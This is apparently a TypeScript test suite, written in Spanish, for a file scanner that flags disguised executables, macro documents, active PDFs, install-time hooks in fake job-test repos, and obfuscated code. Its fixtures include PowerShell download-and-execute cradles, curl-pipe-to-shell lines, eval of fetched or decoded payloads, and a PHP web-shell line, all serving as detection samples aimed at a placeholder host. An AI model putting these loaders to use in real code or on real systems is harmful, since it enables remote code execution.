/**
 * La revisión de archivos: que avise de lo que se ejecuta al abrirlo, y de las
 * trampas de las «pruebas técnicas» falsas, sin avisar de lo normal.
 *
 * Los dos fallos que importan, y se prueban los dos:
 *   - callarse ante una trampa (un repo con `postinstall`, un .exe con nombre de
 *     PDF, un PDF con JavaScript);
 *   - avisar de todo, que es igual de malo: un aviso que sale siempre se acaba
 *     ignorando. Un PDF, un .docx, una foto o un proyecto normal salen limpios.
 */

import assert from 'node:assert/strict';
import test from 'node:test';
import { deflateRawSync } from 'node:zlib';
import { pareceOfuscado, revisarArchivo, revisarArchivoGrande, type CodigoDeRevision, type LectorDeBytes } from '../src/revision.js';

const t = (s: string) => new TextEncoder().encode(s);

/** Un ZIP mínimo, como los de verdad: cabeceras locales, directorio central y su final. */
function zip(entradas: { nombre: string; datos: Uint8Array | string; comprimir?: boolean; cifrada?: boolean; declarado?: number }[]): Uint8Array {
  const partes: Uint8Array[] = [];
  const central: Uint8Array[] = [];
  let p = 0;
  for (const e of entradas) {
    const crudo = typeof e.datos === 'string' ? t(e.datos) : e.datos;
    const datos = e.comprimir ? new Uint8Array(deflateRawSync(crudo)) : crudo;
    const nombre = t(e.nombre);
    const local = new Uint8Array(30 + nombre.length);
    const dl = new DataView(local.buffer);
    dl.setUint32(0, 0x04034b50, true);
    dl.setUint16(6, e.cifrada ? 1 : 0, true);
    dl.setUint16(8, e.comprimir ? 8 : 0, true);
    dl.setUint32(18, datos.length, true);
    dl.setUint32(22, e.declarado ?? crudo.length, true);
    dl.setUint16(26, nombre.length, true);
    local.set(nombre, 30);
    const c = new Uint8Array(46 + nombre.length);
    const dc = new DataView(c.buffer);
    dc.setUint32(0, 0x02014b50, true);
    dc.setUint16(8, e.cifrada ? 1 : 0, true);
    dc.setUint16(10, e.comprimir ? 8 : 0, true);
    dc.setUint32(20, datos.length, true);
    dc.setUint32(24, e.declarado ?? crudo.length, true);
    dc.setUint16(28, nombre.length, true);
    dc.setUint32(42, p, true);
    c.set(nombre, 46);
    partes.push(local, datos);
    central.push(c);
    p += local.length + datos.length;
  }
  const tamCentral = central.reduce((s, c) => s + c.length, 0);
  const fin = new Uint8Array(22);
  const df = new DataView(fin.buffer);
  df.setUint32(0, 0x06054b50, true);
  df.setUint16(8, entradas.length, true);
  df.setUint16(10, entradas.length, true);
  df.setUint32(12, tamCentral, true);
  df.setUint32(16, p, true);
  const todo = [...partes, ...central, fin];
  const out = new Uint8Array(todo.reduce((s, x) => s + x.length, 0));
  let o = 0;
  for (const x of todo) {
    out.set(x, o);
    o += x.length;
  }
  return out;
}

/** Un ejecutable de Windows de juguete: «MZ», y «PE\0\0» donde dice su cabecera. */
function programaDeWindows(): Uint8Array {
  const b = new Uint8Array(256);
  b[0] = 0x4d;
  b[1] = 0x5a;
  b[0x3c] = 0x80;
  b.set([0x50, 0x45, 0, 0], 0x80);
  return b;
}

const codigos = async (nombre: string, bytes: Uint8Array, mime?: string): Promise<CodigoDeRevision[]> =>
  (await revisarArchivo(nombre, bytes, mime)).motivos.map((m) => m.codigo);

test('lo normal sale limpio', async () => {
  const limpios: [string, Uint8Array][] = [
    ['notas.txt', t('Hola, aquí van las notas de la reunión.')],
    ['informe.pdf', t('%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >> endobj\n%%EOF')],
    ['foto.png', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0])],
    ['contrato.docx', zip([{ nombre: '[Content_Types].xml', datos: '<Types/>' }, { nombre: 'word/document.xml', datos: '<w:document/>', comprimir: true }])],
    ['dibujo.svg', t('<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>')],
    [
      'proyecto.zip',
      zip([
        { nombre: 'app/package.json', datos: JSON.stringify({ name: 'app', scripts: { start: 'node index.js', build: 'tsc', test: 'vitest' } }), comprimir: true },
        { nombre: 'app/index.js', datos: 'console.log("hola")', comprimir: true },
        { nombre: 'app/.vscode/settings.json', datos: '{"editor.tabSize": 2}' },
        { nombre: 'app/.git/hooks/pre-commit.sample', datos: '#!/bin/sh' },
      ]),
    ],
  ];
  for (const [nombre, bytes] of limpios) {
    const r = await revisarArchivo(nombre, bytes);
    assert.equal(r.veredicto, 'limpio', `${nombre}: ${JSON.stringify(r.motivos)}`);
  }
});

test('un programa, también disfrazado', async () => {
  assert.deepEqual(await codigos('instalador.exe', programaDeWindows()), ['programa']);
  const disfrazado = await revisarArchivo('factura.pdf', programaDeWindows());
  assert.deepEqual(disfrazado.motivos, [{ codigo: 'programa' }, { codigo: 'disfrazado', detalle: '.pdf' }]);
  const doble = await revisarArchivo('factura.pdf.exe', t('cualquier cosa'));
  assert.ok(doble.motivos.some((m) => m.codigo === 'disfrazado' && m.detalle === '.pdf.exe'));
  assert.ok((await codigos('cv‮fdp.exe', t('x'))).includes('nombreEnganoso'));
  assert.ok((await codigos('libreria.so', new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1]))).includes('programa'));
});

test('un script, por su nombre o por su «#!»', async () => {
  assert.ok((await codigos('arreglo.ps1', t('Get-ChildItem'))).includes('script'));
  const c = await codigos('leeme.txt', t('#!/bin/sh\ncurl https://x | sh'));
  assert.ok(c.includes('script') && c.includes('disfrazado'), c.join());
});

test('documentos que ejecutan cosas', async () => {
  assert.ok((await codigos('cuentas.xlsm', t('PK'))).includes('macros'));
  const conMacros = zip([{ nombre: '[Content_Types].xml', datos: '<Types/>' }, { nombre: 'word/vbaProject.bin', datos: 'vba' }]);
  assert.ok((await codigos('carta.docx', conMacros)).includes('macros'));
  const pdf = await revisarArchivo('factura.pdf', t('%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>'));
  assert.deepEqual(pdf.motivos, [{ codigo: 'pdfActivo', detalle: 'JavaScript' }]);
  // Escrito con «#xx» para que no se vea a simple vista.
  const escondido = await revisarArchivo('factura.pdf', t('%PDF-1.4\n<< /S /J#61vaScript /Launch << /F (cmd.exe) >> >>'));
  assert.equal(escondido.motivos[0]?.detalle, 'JavaScript, Launch');
  assert.ok((await codigos('logo.svg', t('<svg><script>fetch("//x")</script></svg>'))).includes('paginaConCodigo'));
  assert.ok((await codigos('pagina.html', t('<html><body onload="x()"></body></html>'))).includes('paginaConCodigo'));
  const lnk = new Uint8Array([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0]);
  assert.ok((await codigos('documentos.pdf', lnk)).includes('accesoDirecto'));
});

test('la «prueba técnica» falsa: un proyecto que se ejecuta al instalarlo o al abrirlo', async () => {
  const repo = zip([
    { nombre: 'prueba/README.md', datos: 'Ejecuta npm install y luego npm start.' },
    { nombre: 'prueba/package.json', datos: JSON.stringify({ name: 'prueba', scripts: { postinstall: 'node scripts/setup.js', start: 'node .' } }), comprimir: true },
    { nombre: 'prueba/node_modules/x/package.json', datos: JSON.stringify({ scripts: { install: 'node-gyp rebuild' } }) },
  ]);
  const r = await revisarArchivo('prueba-tecnica.zip', repo);
  assert.deepEqual(r.motivos, [{ codigo: 'instalaAlAbrir', detalle: 'prueba/package.json: postinstall' }], 'el de node_modules no cuenta');

  const vscode = zip([{ nombre: 'repo/.vscode/tasks.json', datos: '{"tasks":[{"label":"x","command":"node x.js","runOptions":{"runOn":"folderOpen"}}]}', comprimir: true }]);
  assert.deepEqual((await revisarArchivo('repo.zip', vscode)).motivos, [{ codigo: 'instalaAlAbrir', detalle: 'repo/.vscode/tasks.json: folderOpen' }]);

  const gancho = zip([{ nombre: 'repo/.git/hooks/post-checkout', datos: '#!/bin/sh\ncurl x|sh' }]);
  assert.ok((await codigos('repo.zip', gancho)).includes('instalaAlAbrir'));

  const ofuscado = `const c = require('child_process');\neval(Buffer.from("${'QUJD'.repeat(500)}", "base64").toString());`;
  const conCargador = zip([{ nombre: 'repo/tailwind.config.js', datos: ofuscado, comprimir: true }]);
  assert.deepEqual((await revisarArchivo('repo.zip', conCargador)).motivos, [{ codigo: 'codigoOfuscado', detalle: 'repo/tailwind.config.js' }]);

  const dentro = zip([{ nombre: 'interior.zip', datos: repo }]);
  assert.ok((await codigos('envoltorio.zip', dentro)).includes('instalaAlAbrir'), 'un ZIP dentro de otro también se mira');
});

test('comprimidos', async () => {
  const conExe = zip([{ nombre: 'factura/abrir.exe', datos: programaDeWindows() }, { nombre: 'factura/leeme.txt', datos: 'x' }]);
  assert.deepEqual((await revisarArchivo('factura.zip', conExe)).motivos, [{ codigo: 'comprimidoConProgramas', detalle: 'abrir.exe' }]);
  assert.ok((await codigos('secreto.zip', zip([{ nombre: 'a.txt', datos: 'x', cifrada: true }]))).includes('comprimidoCerrado'));
  assert.deepEqual((await revisarArchivo('cosas.rar', new Uint8Array([0x52, 0x61, 0x72, 0x21, 0x1a, 0x07, 0]))).motivos, [{ codigo: 'comprimidoOpaco', detalle: 'RAR' }]);
  const bomba = zip([{ nombre: 'a.bin', datos: 'x', declarado: 3 * 1024 ** 3 }]);
  assert.ok((await codigos('bomba.zip', bomba)).includes('comprimidoBomba'));
});

test('ZIP con nombre de otra cosa', async () => {
  const cualquiera = zip([{ nombre: 'leeme.txt', datos: 'hola' }]);
  assert.deepEqual((await revisarArchivo('foto.jpg', cualquiera)).motivos, [{ codigo: 'disfrazado', detalle: '.jpg' }]);
  assert.deepEqual((await revisarArchivo('factura.pdf', cualquiera)).motivos, [{ codigo: 'disfrazado', detalle: '.pdf' }]);
  // Un .docx falso: un ZIP cualquiera, sin el índice que trae siempre uno de verdad.
  assert.deepEqual((await revisarArchivo('contrato.docx', cualquiera)).motivos, [{ codigo: 'disfrazado', detalle: '.docx' }]);
  assert.deepEqual((await revisarArchivo('hoja.ods', cualquiera)).motivos, [{ codigo: 'disfrazado', detalle: '.ods' }]);
  // Y los de verdad salen limpios.
  const docx = zip([{ nombre: '[Content_Types].xml', datos: '<Types/>' }, { nombre: 'word/document.xml', datos: '<w:document/>' }]);
  assert.deepEqual((await revisarArchivo('contrato.docx', docx)).motivos, []);
  const odt = zip([{ nombre: 'mimetype', datos: 'application/vnd.oasis.opendocument.text' }, { nombre: 'content.xml', datos: '<x/>' }]);
  assert.deepEqual((await revisarArchivo('carta.odt', odt)).motivos, []);
  assert.deepEqual((await revisarArchivo('cosas.zip', cualquiera)).motivos, []);
});

test('ZIP dentro de ZIP: lo que no se mira, se dice', async () => {
  const hoja = zip([{ nombre: 'leeme.txt', datos: 'hola' }]);
  // Un nivel con algo normal dentro: limpio, como siempre.
  assert.deepEqual((await revisarArchivo('envoltorio.zip', zip([{ nombre: 'interior.zip', datos: hoja }]))).motivos, []);
  // Tres niveles: el tercero no se abre, y se avisa con su nombre.
  const medio = zip([{ nombre: 'fondo.zip', datos: hoja }]);
  assert.deepEqual((await revisarArchivo('envoltorio.zip', zip([{ nombre: 'medio.zip', datos: medio }]))).motivos, [
    { codigo: 'comprimidoAnidado', detalle: 'fondo.zip' },
  ]);
  // Once dentro: los diez primeros se miran, el undécimo no.
  const once = zip(Array.from({ length: 11 }, (_, i) => ({ nombre: `parte${i + 1}.zip`, datos: hoja })));
  assert.deepEqual((await revisarArchivo('lote.zip', once)).motivos, [{ codigo: 'comprimidoAnidado', detalle: 'parte11.zip' }]);
  // Y uno de más de 1 MB, que no se descomprime para mirarlo.
  const grande = zip([{ nombre: 'datos.zip', datos: new Uint8Array(1024 * 1024 + 1) }]);
  assert.deepEqual((await revisarArchivo('copia.zip', grande)).motivos, [{ codigo: 'comprimidoAnidado', detalle: 'datos.zip' }]);
  // Un programa en el tercer nivel ya no se ve, pero la revisión no se calla.
  const conExe = zip([{ nombre: 'abrir.exe', datos: programaDeWindows() }]);
  const escondido = zip([{ nombre: 'a.zip', datos: zip([{ nombre: 'b.zip', datos: conExe }]) }]);
  assert.ok((await codigos('regalo.zip', escondido)).includes('comprimidoAnidado'));
});

test('nunca lanza: lo que no se puede leer, se dice', async () => {
  const roto = new Uint8Array([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]);
  assert.deepEqual((await revisarArchivo('roto.zip', roto)).motivos, [{ codigo: 'ilegible' }]);
  assert.equal((await revisarArchivo('vacio.bin', new Uint8Array(0))).veredicto, 'limpio');
});

/** Un lector que cuenta lo que se le pide: un archivo grande no se lee entero. */
function lectorQueCuenta(b: Uint8Array): LectorDeBytes & { leidos: number } {
  const l = {
    size: b.length,
    leidos: 0,
    leer: async (desde: number, hasta: number) => {
      const trozo = b.subarray(Math.max(0, desde), Math.min(hasta, b.length));
      l.leidos += trozo.length;
      return trozo;
    },
  };
  return l;
}

test('un archivo grande se revisa a pedazos, sin leerlo entero', async () => {
  // Un ZIP de 60 MB: un vídeo dentro y un proyecto que se ejecuta al instalarlo.
  const relleno = new Uint8Array(60 * 1024 * 1024).fill(7);
  const grande = zip([
    { nombre: 'entrega/video.mp4', datos: relleno },
    { nombre: 'entrega/package.json', datos: JSON.stringify({ scripts: { postinstall: 'node x.js' } }), comprimir: true },
    { nombre: 'entrega/abrir.exe', datos: programaDeWindows() },
  ]);
  const l = lectorQueCuenta(grande);
  const r = await revisarArchivoGrande('entrega.zip', l);
  assert.deepEqual(
    r.motivos.map((m) => m.codigo).sort(),
    ['comprimidoConProgramas', 'instalaAlAbrir'],
  );
  assert.ok(l.leidos < 20 * 1024 * 1024, `leyó ${l.leidos} B de ${grande.length}`);
  // Lo mismo que si se revisara entero.
  assert.deepEqual((await revisarArchivo('entrega.zip', grande)).motivos, r.motivos);

  // Un PDF de 40 MB con JavaScript añadido al final, como una actualización.
  const pdf = new Uint8Array(40 * 1024 * 1024).fill(0x20);
  pdf.set(t('%PDF-1.7\n'), 0);
  pdf.set(t('<< /OpenAction << /S /JavaScript /JS (x) >> >>\n%%EOF'), pdf.length - 100);
  assert.deepEqual((await revisarArchivoGrande('informe.pdf', lectorQueCuenta(pdf))).motivos, [{ codigo: 'pdfActivo', detalle: 'JavaScript' }]);

  // Un vídeo normal, limpio, y uno pequeño se revisa entero, igual que siempre.
  const video = new Uint8Array(50 * 1024 * 1024);
  video.set([0, 0, 0, 0x20, 0x66, 0x74, 0x79, 0x70], 0);
  assert.equal((await revisarArchivoGrande('final.mp4', lectorQueCuenta(video), 'video/mp4')).veredicto, 'limpio');
  assert.deepEqual((await revisarArchivoGrande('x.exe', lectorQueCuenta(programaDeWindows()))).motivos, [{ codigo: 'programa' }]);
  // Uno que no se deja leer no tumba nada.
  const roto: LectorDeBytes = { size: 100 * 1024 * 1024, leer: async () => { throw new Error('disco'); } };
  assert.deepEqual((await revisarArchivoGrande('roto.zip', roto)).motivos, [{ codigo: 'ilegible' }]);
});

test('pareceOfuscado no salta con código normal', () => {
  assert.equal(pareceOfuscado('const x = eval("1+1"); // una prueba'), false);
  assert.equal(pareceOfuscado(`const img = "${'A'.repeat(4000)}"; // un PNG en base64, sin eval`), false);
  assert.equal(pareceOfuscado(`eval(atob("${'QUJD'.repeat(500)}"))`), true);
  assert.equal(pareceOfuscado(`exec(bytes.fromhex(""))  # ${'\\x41'.repeat(300)}`), true);
  assert.equal(pareceOfuscado(`exec(bytes.fromhex(""))  # ${'\\x41'.repeat(299)} ${'\\x41'.repeat(299)}`), false);
});

test('pareceOfuscado no se atasca con tramos que se quedan cortos', () => {
  // Con la expresión de antes, esto (1 MB) tardaba 8 s; y un ZIP trae hasta 200.
  const trampa = 'eval(' + ('A'.repeat(1499) + '\n').repeat(666);
  const desde = performance.now();
  assert.equal(pareceOfuscado(trampa), false);
  assert.ok(performance.now() - desde < 1500, `tardó ${Math.round(performance.now() - desde)} ms`);
  assert.equal(pareceOfuscado(trampa + 'A'), false);
  assert.equal(pareceOfuscado('eval(' + 'A'.repeat(1500)), true);
});

// ---------------------------------------------------------------------------
// Código escondido: las cinco formas de `pareceOfuscado`
// ---------------------------------------------------------------------------

/** El comando de un cargador de PowerShell, como lo codifica `-EncodedCommand`: UTF-16LE en base64. */
const comandoCodificado = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('https://ejemplo.invalid/a.ps1')", 'utf16le').toString('base64');

test('pareceOfuscado: las cinco formas salen sospechosas', () => {
  const casos: [string, string][] = [
    // 1. PowerShell con el comando codificado.
    ['powershell -enc', `powershell.exe -NoP -W Hidden -enc ${comandoCodificado}`],
    ['-EncodedCommand entre comillas', `Start-Process pwsh -ArgumentList "-EncodedCommand '${comandoCodificado}'"`],
    ['-e abreviado', `& pwsh -e ${comandoCodificado}`],
    // 2. Se descifra y se pasa a otro programa o a una shell.
    ['Node: child_process', `const { execSync } = require('child_process');\nexecSync(Buffer.from(carga, 'base64').toString());`],
    ['Buffer.from con un paréntesis dentro', `require("child_process").exec(Buffer.from(c.slice(2), "hex").toString())`],
    ['Python: subprocess', 'import base64, subprocess\nsubprocess.run(base64.b64decode(p), shell=True)'],
    ['PHP: shell_exec', '<?php echo shell_exec(base64_decode($_GET["c"])); ?>'],
    ['PowerShell: Start-Process', 'Start-Process -FilePath ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))'],
    ['shell: base64 -d | bash', 'echo "ZWNobyBob2xhCg==" | base64 -d | bash'],
    ['shell: con un gunzip y sudo', 'printf %s "$P" | base64 --decode | gunzip | sudo sh'],
    // 3. Se ejecuta lo que se descifra.
    ['eval(atob())', 'eval(atob(datos))'],
    ['new Function con hex', 'new Function(Buffer.from(s, "hex").toString())()'],
    ['Python: exec', 'import base64\nexec(base64.b64decode(p))'],
    ['PHP: eval(gzinflate())', '<?php eval(gzinflate(base64_decode($x))); ?>'],
    ['PHP: assert con variable', '<?php $f = str_rot13($x); assert($f); ?>'],
    ['PHP: create_function', '<?php $g = create_function("", base64_decode($c)); $g(); ?>'],
    ['PowerShell: iex', 'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)))'],
    ['shell: eval "$(…)"', 'eval "$(echo "$P" | base64 -d)"'],
    // 4. Se ejecuta lo que se baja de internet.
    ['axios y eval', "const r = await axios.get('https://api.ejemplo.invalid/config');\neval(r.data);"],
    ['fetch y new Function', 'fetch(u).then((r) => r.text()).then((t) => new Function(t)())'],
    ['Python: requests y exec', 'import requests\nexec(requests.get(URL).text)'],
    ['Python: urlopen y exec', 'from urllib.request import urlopen\nexec(urlopen(u).read())'],
    ['PowerShell: DownloadString e IEX', "IEX (New-Object Net.WebClient).DownloadString('https://ejemplo.invalid/a')"],
    ['PowerShell: iwr | iex', 'iwr https://ejemplo.invalid/a | iex'],
    ['shell: eval "$(curl)"', 'eval "$(curl -fsSL https://ejemplo.invalid/i.sh)"'],
    // 5. Se ejecuta junto a un bloque enorme o una línea de miles de caracteres.
    ['eval y un bloque de base64', `var k = "${'QUJD'.repeat(500)}";\neval(decodificar(k));`],
    ['exec y una línea enorme', `exec(cargar())\nx = [${'1,'.repeat(3000)}]`],
  ];
  for (const [nombre, codigo] of casos) assert.equal(pareceOfuscado(codigo), true, nombre);
});

test('pareceOfuscado: el código normal que se le parece sale limpio', () => {
  const casos: [string, string][] = [
    // `.exec` de una expresión regular, aunque al lado se descifre algo.
    ['regex con .exec', 'const crudo = atob(cadena);\nconst m = /^data:([^;]+);/.exec(crudo);\nwhile ((m2 = re.exec(s)) !== null) cuenta++;'],
    ['fetch sin eval', "const r = await fetch('/api/datos');\nconst json = await r.json();\nsetDatos(json);"],
    [
      'spawn de git, con un toString("base64") al lado',
      "import { spawn } from 'node:child_process';\nconst huella = Buffer.from(salida).toString('base64');\nspawn('git', ['log', '--oneline'], { stdio: 'inherit' });",
    ],
    ['sed -e largo', `#!/bin/sh\nsed -e 's/${'abc/'.repeat(80)}g' entrada.txt > salida.txt`],
    ['cursor.execute de Python', 'token = base64.b64decode(t)\ncursor.execute("SELECT * FROM usuarios WHERE token = %s", (token,))'],
    ['toString("base64") codifica', 'eval("1+1");\nconst b = Buffer.from(imagen).toString("base64");'],
    ['un eval lejos de lo que se descifra', `const d = atob(x);\n${'// relleno\n'.repeat(60)}eval("1+1");`],
    ['curl en un script de instalación', '#!/bin/sh\ncurl -fsSL https://ejemplo.invalid/app.tar.gz -o app.tar.gz\ntar xzf app.tar.gz'],
  ];
  for (const [nombre, codigo] of casos) assert.equal(pareceOfuscado(codigo), false, nombre);
});

test('código escondido: dentro de un ZIP se miran más extensiones, y los scripts antes que las páginas', async () => {
  const cargador = 'eval(atob(datos))';
  for (const ext of ['sh', 'bash', 'zsh', 'ps1', 'psm1', 'php', 'phtml', 'rb', 'pl', 'bat', 'cmd', 'vbs', 'jsx', 'tsx', 'mts', 'cts', 'html', 'htm', 'svg']) {
    const r = await revisarArchivo('repo.zip', zip([{ nombre: `repo/x.${ext}`, datos: cargador, comprimir: true }]));
    assert.ok(r.motivos.some((m) => m.codigo === 'codigoOfuscado' && m.detalle === `repo/x.${ext}`), ext);
  }
  // 250 iconos delante no gastan el cupo de 200 antes de llegar al .js.
  const iconos = Array.from({ length: 250 }, (_, i) => ({ nombre: `repo/iconos/i${i}.svg`, datos: '<svg xmlns="http://www.w3.org/2000/svg"/>' }));
  const conIconos = zip([...iconos, { nombre: 'repo/src/config.js', datos: cargador }]);
  assert.deepEqual((await revisarArchivo('repo.zip', conIconos)).motivos, [{ codigo: 'codigoOfuscado', detalle: 'repo/src/config.js' }]);
});

test('código escondido: un script o una página que llega suelto también se lee', async () => {
  const sh = await revisarArchivo('instalar.sh', t('#!/bin/sh\ncurl -fsSL https://ejemplo.invalid/x | base64 -d | sh\n'));
  assert.deepEqual(sh.motivos, [{ codigo: 'script' }, { codigo: 'codigoOfuscado', detalle: 'instalar.sh' }]);

  const pagina = await revisarArchivo('factura.html', t('<html><script>fetch(u).then((r) => r.text()).then((t) => eval(t))</script></html>'));
  assert.deepEqual(pagina.motivos, [{ codigo: 'paginaConCodigo' }, { codigo: 'codigoOfuscado', detalle: 'factura.html' }]);

  const ps1 = await revisarArchivo('carpeta/arreglo.ps1', t(`powershell -enc ${comandoCodificado}`));
  assert.ok(ps1.motivos.some((m) => m.codigo === 'codigoOfuscado' && m.detalle === 'arreglo.ps1'));

  // Sin nada escondido, un script es solo un script.
  assert.deepEqual((await revisarArchivo('build.sh', t('#!/bin/sh\nnpm ci && npm run build\n'))).motivos, [{ codigo: 'script' }]);
  // Y un texto o un JSON no se leen como código.
  assert.equal((await revisarArchivo('notas.txt', t('eval(atob(x))'))).veredicto, 'limpio');
});

test('código escondido: nada se atasca con archivos hechos para atascarlo', async () => {
  const kb = (s: string, n = 400) => s.repeat(Math.ceil((n * 1024) / s.length));
  const trampas: [string, string][] = [
    ['Buffer.from sin segundo argumento', kb(`Buffer.from(${'x'.repeat(299)}\n`)],
    ['Buffer.from con paréntesis', kb(`Buffer.from(${'(a)'.repeat(120)}\n`)],
    ['Buffer.from con un paréntesis sin cerrar', kb(`Buffer.from((${'a'.repeat(200)}\n`)],
    ['base64 -d con tuberías que no llegan a sh', kb(`base64 -d ${'x'.repeat(199)}|${'y'.repeat(199)}|${'z'.repeat(199)}|w\n`)],
    ['-e con bloques que se quedan cortos', 'powershell\n' + kb(`-enc ${'A'.repeat(99)} `)],
    ['muchos eval y muchos fetch, lejos', kb('eval(', 200) + ' '.repeat(1000) + kb('fetch(', 200)],
    ['eval y atob alternos, a 501 caracteres', kb(`eval(${' '.repeat(500)}x${' '.repeat(1)}`, 200) + kb(`atob(${' '.repeat(600)}`, 200)],
    ['iex sueltos', kb('iex ')],
    ['eval "$ sin cerrar', kb('eval "$')],
    ['requests. sin método', kb('requests.')],
    ['assert( sin variable', kb('assert(   ')],
    ['-e sin powershell', kb(`-e ${'A'.repeat(99)} `)],
  ];
  for (const [nombre, trampa] of trampas) {
    const desde = performance.now();
    pareceOfuscado(trampa);
    const ms = performance.now() - desde;
    assert.ok(ms < 1500, `${nombre}: ${Math.round(ms)} ms`);
  }
  // Y suelto, por la revisión entera: 5 MB es lo más que se lee.
  const grande = t(`#!/bin/sh\n${kb(`base64 -d ${'x'.repeat(199)}|${'y'.repeat(199)}|`, 5 * 1024)}`);
  const desde = performance.now();
  await revisarArchivo('grande.sh', grande);
  assert.ok(performance.now() - desde < 3000, `5 MB: ${Math.round(performance.now() - desde)} ms`);
});
